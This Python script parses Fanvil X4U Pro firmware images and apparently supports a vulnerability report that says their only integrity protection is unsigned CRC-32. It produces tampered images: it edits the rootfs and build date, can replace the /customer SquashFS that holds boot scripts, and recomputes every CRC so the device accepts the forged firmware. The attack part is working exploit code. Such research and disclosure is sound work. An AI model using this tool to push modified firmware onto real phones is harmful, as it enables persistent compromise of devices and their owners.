#!/usr/bin/env python3
"""Fanvil '.z' firmware image helper for B15-17 (Fanvil X4U Pro, 2.12.26.4).

The file holds two packets back to back.  Every integrity value in it is a plain CRC-32
(reflected, poly 0xEDB88320, init 0xFFFFFFFF, NO final xor = "crc32_noinv") stored in the image
itself; nothing is signed.  Offsets are for the vendor image
x4upro-fanvil-release-ff01-6903-2.12.26.4-krnlvUT2026-09-18-17.00.57.z (0x201b214 bytes):

  packet A
  0x000   16   magic "+<_>)<(>*<&>^<%>"                    (ota-upgrade-cgi / XGUI memcmp)
  0x010  0x40  packet header, product id "6903" at +0x3c    (strncmp with the device pid/group)
  0x040  0x20  "BINN=" header                               (memcmp "BINN", material gate)
  0x060   12  TypeHdr {magic=0x7d9f8001, type=0, crc32}     ota_CrcTypeHdr = crc32_noinv(first 8 B)
  0x06c 0x108  BinHdr = 11 x {crc32,size,id} BE, date @+0x84, hdr crc @+0x104
                                                            ota_CrcBinHdr = crc32_noinv(first 0x104 B)
        entries: id1 kernel uImage, id3 rootfs, id6 /config, id8 firmwarefs, terminator {0xffffffff,0,11}
  packet B ("unifirmware", ota_file_upgrade_from_fp -> handler @0x655c)
  0x1d590d4 0x20 uniTypeHdr {magic=0x8ca09112, type=1, count=1, crc32 @+0x1c}
  0x1d590f4 0x18 uniPidHdr  {pid "3096", crc32 @+0x14}; pid compared with ota_ctrlPidGet() (memcmp, 4)
     both: ota_Crc(hdr, n) = crc32_noinv(first n-4 bytes) after ntohl() swapped words +0,+4,+8,0x1c resp. +0,0x14
  0x1d5910c 0x108 BinHdr (id5 /customer SquashFS), followed by payload at 0x1d59214

All header CRCs are computed over the header as it sits in the file after ntohl() swapped each
32-bit word (that is what ota_ntoh_TypeHdr / ota_ntoh_BinHdr leave in memory), i.e. over the
dword-byte-swapped bytes.

usage:
  craft.py info <file.z>
  craft.py make <vendor.z> <outdir> [replacement /customer SquashFS]
                writes t1_vendor.z, t2_tampered_stale_crc.z, t3_tampered_restamped.z
"""
import hashlib
import os
import struct
import sys
import zlib

MAGIC = b'+<_>)<(>*<&>^<%>'
LEN_A, LEN_B, TYPE, BIN, DATA = 0x2d, 0x50, 0x60, 0x6c, 0x174
noinv = lambda b: zlib.crc32(b) ^ 0xFFFFFFFF
bswap = lambda b: b''.join(b[i:i + 4][::-1] for i in range(0, len(b), 4))


def be(d, o):
    return struct.unpack('>I', d[o:o + 4])[0]


def entries(d, bin_off):
    out, off = [], None
    for i in range(11):
        crc, size, nid = struct.unpack('>III', d[bin_off + 12 * i: bin_off + 12 * i + 12])
        if size == 0:
            out.append((i, None, 0, crc, nid))
            break
        out.append((i, off, size, crc, nid))
        off = size if off is None else off + size
    return out


def layout(d):
    """Return dict with the offsets of both packets of an image."""
    a = entries(d, BIN)
    off = DATA
    for i, _, size, _, _ in a:
        off += size
    u = off                                   # uniTypeHdr
    p = u + 0x20                              # uniPidHdr
    b = p + 0x18                              # BinHdr of packet B
    bl = entries(d, b)
    pend = b + 0x108 + sum(e[2] for e in bl)
    return dict(u=u, p=p, b=b, pend=pend, A=a, B=bl)


def crcs_a(d):
    """CRC32 fields of packet A in check order: TypeHdr, BinHdr, entries."""
    res = [('TypeHdr.crc', TYPE + 8, noinv(bswap(d[TYPE:TYPE + 8])))]
    res.append(('BinHdr.crc', BIN + 0x104, noinv(bswap(d[BIN:BIN + 11 * 12]) + d[BIN + 11 * 12:BIN + 0x104])))
    off = DATA
    for i, _, size, _, nid in entries(d, BIN):
        if size:
            res.append(('entry%d(id %d).crc' % (i, nid), BIN + 12 * i, noinv(d[off:off + size])))
            off += size
    return res


def crcs_b(d):
    """CRC32 fields of packet B: uniTypeHdr, uniPidHdr, BinHdr, entries."""
    L = layout(d)
    # ota_Crc(hdr, n) = crc32_noinv(0xffffffff, hdr, n - 4) over the buffer AFTER ota_ntoh_uniTypeHdr /
    # ota_ntoh_uniPidHdr swapped words +0,+4,+8 (+0x1c) resp. +0 (+0x14) -> words 0..0xc resp. 0..4 byte-swapped
    u, p = L['u'], L['p']
    res = [('uniTypeHdr.crc', u + 0x1c, noinv(bswap(d[u:u + 12]) + d[u + 12:u + 0x1c])),
           ('uniPidHdr.crc', p + 0x14, noinv(bswap(d[p:p + 4]) + d[p + 4:p + 0x14]))]
    b = L['b']
    res.append(('BinHdr2.crc', b + 0x104, noinv(bswap(d[b:b + 11 * 12]) + d[b + 11 * 12:b + 0x104])))
    off = b + 0x108
    for i, _, size, _, nid in entries(d, b):
        if size:
            res.append(('entry%d(id %d).crc' % (i, nid), b + 12 * i, noinv(d[off:off + size])))
            off += size
    return res


def restamp(d):
    d = bytearray(d)
    # order matters on the device: the entry crc fields lie inside the bytes covered by the BinHdr crc
    # (and the BinHdr is swapped by ota_ntoh_BinHdr before ota_CrcBinHdr runs), so write payload
    # crcs first and the header crcs last
    for f in crcs_a(d) + crcs_b(d):          # 1. payload crcs (they are covered by the header crcs)
        if f[0].startswith('entry'):
            struct.pack_into('>I', d, f[1], f[2])
    for f in crcs_a(d) + crcs_b(d):          # 2. header crcs, recomputed over the updated header
        if not f[0].startswith('entry'):
            struct.pack_into('>I', d, f[1], f[2])
    struct.pack_into('>I', d, LEN_B, len(d) - 0x60)
    struct.pack_into('>I', d, LEN_A, len(d) - 0x40)
    return bytes(d)


def info(path):
    d = open(path, 'rb').read()
    L = layout(d)
    print('file            %s (%d bytes, 0x%x)' % (os.path.basename(path), len(d), len(d)))
    print('sha256          %s' % hashlib.sha256(d).hexdigest())
    print('magic           %r  product id @0x3c=%r  BINN=%r' % (d[0:16], d[0x3c:0x40], d[0x40:0x44]))
    print('length fields   @0x2d=0x%x (= len-0x40)  @0x50=0x%x (= len-0x60)' % (be(d, LEN_A), be(d, LEN_B)))
    print('TypeHdr         magic=%08x type=%d' % (be(d, TYPE), be(d, TYPE + 4)))
    print('uniTypeHdr      magic=%08x type=%d count=%d   uniPidHdr pid=%r' % (
        be(d, L['u']), be(d, L['u'] + 4), be(d, L['u'] + 8), d[L['p']:L['p'] + 4]))
    ok = True
    for name, fld, val in crcs_a(d) + crcs_b(d):
        st = be(d, fld)
        ok &= st == val
        print('  %-18s stored=%08x  computed=%08x  %s' % (name, st, val, 'OK' if st == val else 'MISMATCH'))
    for tag, bin_off in (('A', BIN), ('B', L['b'])):
        off = (DATA if tag == 'A' else L['b'] + 0x108)
        for i, _, size, crc, nid in entries(d, bin_off):
            if size:
                print('  packet %s entry%d id=%-2d off=0x%08x size=0x%08x first=%r' % (tag, i, nid, off, size, d[off:off + 4]))
                off += size
            else:
                print('  packet %s entry%d terminator crc=%08x size=0 id=%d' % (tag, i, crc, nid))
    print('end of packet B 0x%x == file length: %s' % (L['pend'], L['pend'] == len(d)))
    print('RESULT: %s' % ('every CRC32 field matches' if ok else 'CRC32 MISMATCH'))


def make(src, outdir, customer_replacement=None):
    os.makedirs(outdir, exist_ok=True)
    orig = open(src, 'rb').read()
    assert orig[0:16] == MAGIC and restamp(orig) == orig, 'vendor image does not round-trip'
    L = layout(orig)
    files = {'t1_vendor.z': orig}

    t = bytearray(orig)
    # (1) attacker edits: build date string in the BinHdr of packet A and the mkfs_time field of
    #     the rootfs SquashFS superblock (entry 1, id 3)
    assert t[0xf0:0xf0 + 24] == b'Fri Sep 18 17:00:56 2026'
    t[0xf0:0xf0 + 24] = b'ATTACKER-BUILD! 2026-12-29'[:24]
    rootfs_off = DATA + L['A'][0][2]
    assert t[rootfs_off:rootfs_off + 4] == b'hsqs'
    struct.pack_into('<I', t, rootfs_off + 8, 0xdeadbeef)
    if customer_replacement:
        # (2) the attacker replaces the /customer SquashFS of packet B (boot scripts + XGUI start)
        new = open(customer_replacement, 'rb').read()
        assert new[:4] == b'hsqs' and len(new) <= L['B'][0][2]
        old = L['B'][0][2]
        blob = new + b'\0' * (old - len(new))          # keep the partition-sized image length
        t[L['b'] + 0x108: L['b'] + 0x108 + old] = blob
        struct.pack_into('>I', t, L['b'] + 4, len(new))  # entry0.size = real SquashFS length
    t = bytes(t)
    files['t2_tampered_stale_crc.z'] = t               # modified, CRC32 fields left as shipped
    files['t3_tampered_restamped.z'] = restamp(t)      # modified, CRC32 fields recomputed
    for name, blob in files.items():
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(blob)
        diff = sum(1 for a, b in zip(orig, blob) if a != b) if len(orig) == len(blob) else -1
        print('%-28s %9d bytes  sha256=%s  bytes differing from vendor: %d' % (
            name, len(blob), hashlib.sha256(blob).hexdigest(), diff))
    print('restamp(vendor) == vendor:', restamp(orig) == orig)


if __name__ == '__main__':
    if len(sys.argv) >= 3 and sys.argv[1] == 'info':
        info(sys.argv[2])
    elif len(sys.argv) >= 4 and sys.argv[1] == 'make':
        make(sys.argv[2], sys.argv[3], sys.argv[4] if len(sys.argv) > 4 else None)
    else:
        sys.exit(__doc__)
